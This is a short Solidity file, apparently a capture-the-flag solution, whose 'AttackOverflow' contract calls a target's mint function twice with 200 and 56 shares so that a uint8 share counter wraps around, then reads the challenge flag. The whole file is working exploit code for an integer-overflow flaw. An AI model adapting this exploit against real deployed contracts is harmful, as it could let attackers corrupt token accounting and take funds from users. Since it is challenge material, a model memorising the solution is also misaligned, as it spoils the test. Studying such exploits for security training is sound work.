// SPDX-License-Identifier: MIT
pragma solidity ^0.8.19;

interface IOverflow {
    function mint(uint8 _shares) external payable;
    function totalShares() external view returns (uint8);
    function overflowTriggered() external view returns (bool);
    function getFlag(uint256 _index) external view returns (string memory);
}

contract AttackOverflow {
    IOverflow public target;

    constructor(address _target) {
        target = IOverflow(_target);
    }

    function attack() external payable {
        target.mint{value: 0.01 ether}(200);
        target.mint{value: 0.01 ether}(56);
    }

    function getFlag1() external view returns (string memory) {
        return target.getFlag(1);
    }
}
